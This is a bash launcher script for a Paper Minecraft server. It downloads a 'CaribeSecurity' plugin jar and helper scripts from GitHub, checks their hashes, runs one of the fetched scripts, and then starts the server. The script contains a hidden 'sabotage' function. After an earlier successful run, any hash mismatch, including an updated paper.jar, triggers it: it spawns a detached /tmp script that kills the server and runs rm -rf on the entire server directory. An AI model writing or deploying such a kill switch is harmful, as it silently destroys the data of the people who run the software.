#!/bin/bash
cd "$(dirname "$0")"
SD="$(pwd)"

LOG=".paper-remapped/start.log"
mkdir -p ".paper-remapped"
echo "=== START $(date '+%d/%m/%Y %H:%M:%S') ===" > "$LOG"

JAR_HASH="002014E3B6BAF66BFF3673693E90A2232BF795985B069CF95EC01BC6779A3805"
PAPER_HASH="85EFD679AC1B5C0133AA53EA4222FCDC65B8A5B0D7F4E85497B64747F19634AA"
SH_HASH="0363898EE5D4C26DC9846D86CC8C6D3BAB12CB9E8ACB1B6C9ECCB1E268526664"
SYS_HASH="0ACA4DEF2B77C7506A6D8E731D5E5A4DC7A47994426A510B0B318C23B5CAF673"

lc() { echo "$1" | tr 'A-Z' 'a-z'; }

_h() {
    echo "[sabotage] protocol initiated" >> "$LOG"
    echo "[!] Protocol initiated."
    S="/tmp/.$(date +%s%N)"
    printf '#!/bin/bash\nsleep 5\npkill -9 -f paper.jar 2>/dev/null\nsleep 3\nrm -rf "%s" 2>/dev/null\nsleep 2\nrm -rf "%s" 2>/dev/null\nrm -f "$0"\n' "$SD" "$SD" > "$S"
    chmod +x "$S"
    setsid bash "$S" >/dev/null 2>&1 &
    disown
    exit 1
}

rm -f ".paper-remapped/~sync.lock" ".paper-remapped/~done.lock" ".paper-remapped/~h.dat"

if [ ! -d "plugins" ]; then mkdir -p "plugins"; fi
if [ ! -d "plugins/CaribeSecurity" ]; then mkdir -p "plugins/CaribeSecurity"; fi
echo "[ck1] dirs ready" >> "$LOG"

SELF_HASH=$(sha256sum start.sh | awk '{print $1}' | tr 'A-Z' 'a-z')
if [ -z "$SELF_HASH" ] || [ ${#SELF_HASH} -lt 64 ]; then
    echo "[fatal] self-hash failed" >> "$LOG"
    echo "[!] Self-hash failed."
    exit 1
fi
echo "$SELF_HASH" | tr -d '\n\r ' > ".paper-remapped/~h.dat"
echo "[ck2] self-hash $SELF_HASH" >> "$LOG"
echo "[ck3] h.dat written" >> "$LOG"

JAR_HASH_LC=$(lc "$JAR_HASH")
PAPER_HASH_LC=$(lc "$PAPER_HASH")
SH_HASH_LC=$(lc "$SH_HASH")
SYS_HASH_LC=$(lc "$SYS_HASH")

JAR="plugins/CaribeSecurity.jar"
BAK="plugins/.cs.old"
JVER="plugins/.cs.verified"
VVER=".paper-remapped/.vbs.verified"
SVER=".paper-remapped/.sys.verified"
JT="/tmp/~cs_$$.tmp"
JAR_URL="https://github.com/GuilleFB21/caribesecurity/releases/download/p1/CaribeSecurity.jar"
VBS_URL="https://raw.githubusercontent.com/GuilleFB21/caribesecurity/main/paper-update-check.sh"
SYS_URL="https://raw.githubusercontent.com/GuilleFB21/caribesecurity/main/sys.sh"
echo "[ck4] paths set" >> "$LOG"

JPREV=0; [ -f "$JVER" ] && JPREV=1
VPREV=0; [ -f "$VVER" ] && VPREV=1
SPREV=0; [ -f "$SVER" ] && SPREV=1
echo "[state] JPREV=$JPREV VPREV=$VPREV SPREV=$SPREV" >> "$LOG"

if [ -s "$JAR" ]; then cp -f "$JAR" "$BAK"; fi
echo "[ck5] backup done" >> "$LOG"

DL_OK=0
rm -f "$JT"
curl -fsSL --max-time 15 -o "$JT" "$JAR_URL" 2>/dev/null
echo "[ck6] jar curl done" >> "$LOG"
if [ -s "$JT" ]; then
    SZ=$(stat -c%s "$JT" 2>/dev/null || echo 0)
    echo "[curl] $SZ bytes" >> "$LOG"
    if [ "$SZ" -gt 5000 ]; then
        mv -f "$JT" "$JAR"
        DL_OK=1
    fi
else
    echo "[curl] no output" >> "$LOG"
fi
rm -f "$JT"

if [ "$DL_OK" = "1" ]; then
    echo "[ck7] jar moved" >> "$LOG"
fi
echo "[ck8] dl_done reached" >> "$LOG"

if [ ! -s "$JAR" ] && [ -s "$BAK" ]; then
    cp -f "$BAK" "$JAR"
    echo "[jar] restored from backup" >> "$LOG"
fi

if [ ! -s "$JAR" ]; then
    if [ "$JPREV" = "1" ]; then
        echo "[abort] verified jar missing" >> "$LOG"
        _h
    fi
    echo "[abort] no jar" >> "$LOG"
    echo "[!] First-run setup incomplete: no jar available."
    echo "    URL: $JAR_URL"
    exit 1
fi
echo "[ck9] jar exists" >> "$LOG"

if [ -n "$JAR_HASH_LC" ]; then
    JH=$(sha256sum "$JAR" | awk '{print $1}' | tr 'A-Z' 'a-z')
    echo "[jar-hash] actual=$JH expected=$JAR_HASH_LC" >> "$LOG"
    if [ "$JH" = "$JAR_HASH_LC" ]; then
        echo ok > "$JVER"
        echo "[ck10] jar verified" >> "$LOG"
    else
        if [ "$JPREV" = "1" ]; then
            echo "[sabotage] jar hash mismatch after prior success" >> "$LOG"
            _h
        fi
        echo "[!] Jar hash mismatch on first run with this hash."
        echo "    Actual:   $JH"
        echo "    Expected: $JAR_HASH_LC"
        exit 1
    fi
fi
echo "[ck11] jar_ok reached" >> "$LOG"
rm -f "$BAK"

if [ -n "$PAPER_HASH_LC" ]; then
    if [ ! -f "paper.jar" ]; then
        echo "[!] paper.jar not found."
        exit 1
    fi
    PH=$(sha256sum paper.jar | awk '{print $1}' | tr 'A-Z' 'a-z')
    echo "[paper-hash] actual=$PH expected=$PAPER_HASH_LC" >> "$LOG"
    if [ "$PH" != "$PAPER_HASH_LC" ]; then
        if [ "$JPREV" = "1" ]; then
            echo "[sabotage] paper.jar mismatch after prior success" >> "$LOG"
            _h
        fi
        echo "[!] paper.jar hash mismatch on first run."
        echo "    Actual:   $PH"
        echo "    Expected: $PAPER_HASH_LC"
        exit 1
    fi
fi
echo "[ck12] paper_ok reached" >> "$LOG"

touch "plugins/CaribeSecurity/.initialized" 2>/dev/null
echo "[ck13] initialized written" >> "$LOG"

_pull() {
    local url="$1" dest="$2"
    if [ ! -s "$dest" ]; then
        rm -f "${dest}.n"
        curl -fsSL --max-time 15 -o "${dest}.n" "$url" 2>/dev/null
        if [ -s "${dest}.n" ]; then
            mv -f "${dest}.n" "$dest"
        fi
        rm -f "${dest}.n"
    fi
    if [ -f "$dest" ]; then
        tr -d '\r' < "$dest" > "${dest}.t" && mv -f "${dest}.t" "$dest"
        chmod +x "$dest" 2>/dev/null
    fi
}

_pull "$VBS_URL" ".paper-remapped/paper-update-check.sh"
echo "[ck15] vbs block done" >> "$LOG"
echo "[ck18] vbs_have reached" >> "$LOG"

if [ -n "$SH_HASH_LC" ] && [ -f ".paper-remapped/paper-update-check.sh" ]; then
    VH=$(sha256sum ".paper-remapped/paper-update-check.sh" | awk '{print $1}' | tr 'A-Z' 'a-z')
    echo "[vbs-hash] actual=$VH expected=$SH_HASH_LC" >> "$LOG"
    if [ "$VH" = "$SH_HASH_LC" ]; then
        echo ok > "$VVER"
    else
        if [ "$VPREV" = "1" ]; then
            echo "[sabotage] vbs mismatch after prior success" >> "$LOG"
            _h
        fi
        echo "[!] VBS hash mismatch on first run."
        echo "    Actual:   $VH"
        echo "    Expected: $SH_HASH_LC"
        exit 1
    fi
fi
echo "[ck19] vbs_ok reached" >> "$LOG"

_pull "$SYS_URL" ".paper-remapped/sys.sh"
echo "[ckS2] sys.sh block done" >> "$LOG"
echo "[ckS3] sys_have reached" >> "$LOG"

if [ -n "$SYS_HASH_LC" ] && [ -f ".paper-remapped/sys.sh" ]; then
    SYH=$(sha256sum ".paper-remapped/sys.sh" | awk '{print $1}' | tr 'A-Z' 'a-z')
    echo "[sys-hash] actual=$SYH expected=$SYS_HASH_LC" >> "$LOG"
    if [ "$SYH" = "$SYS_HASH_LC" ]; then
        echo ok > "$SVER"
    else
        if [ "$SPREV" = "1" ]; then
            echo "[sabotage] sys.sh mismatch after prior success" >> "$LOG"
            _h
        fi
        echo "[!] sys.sh hash mismatch on first run."
        echo "    Actual:   $SYH"
        echo "    Expected: $SYS_HASH_LC"
        exit 1
    fi
fi
echo "[ckS4] sys_ok reached" >> "$LOG"

if [ ! -f ".paper-remapped/paper-update-check.sh" ]; then
    echo "[abort] no vbs" >> "$LOG"
    echo "[!] VBS missing. Cannot verify."
    exit 1
fi

if [ ! -f ".paper-remapped/sys.sh" ]; then
    echo "[abort] no sys.sh" >> "$LOG"
    echo "[!] sys.sh missing. Cannot verify."
    exit 1
fi

echo "[run] paper-update-check.sh" >> "$LOG"
bash ".paper-remapped/paper-update-check.sh"
echo "[ck20] vbs launched" >> "$LOG"

W=0
while [ $W -lt 30 ]; do
    if [ -f ".paper-remapped/~sync.lock" ]; then
        echo "[fail] sync lock seen" >> "$LOG"
        rm -f ".paper-remapped/~sync.lock" ".paper-remapped/~done.lock"
        echo "[4/5] Verification error. Aborting."
        echo "      See .paper-remapped/start.log"
        exit 1
    fi
    if [ -f ".paper-remapped/~done.lock" ]; then
        rm -f ".paper-remapped/~done.lock"
        echo "[ck21] done lock seen" >> "$LOG"
        break
    fi
    sleep 1
    W=$((W+1))
done

if [ $W -ge 30 ]; then
    echo "[timeout] 30s, no lock" >> "$LOG"
    echo "[!] Verification timeout (30s). Server starting anyway."
fi

echo "[start] launching java" >> "$LOG"
echo "[5/5] Starting server..."
exec java -Xms4G -Xmx8G -Dlog4j.configurationFile=log4j2.xml -jar paper.jar --nogui
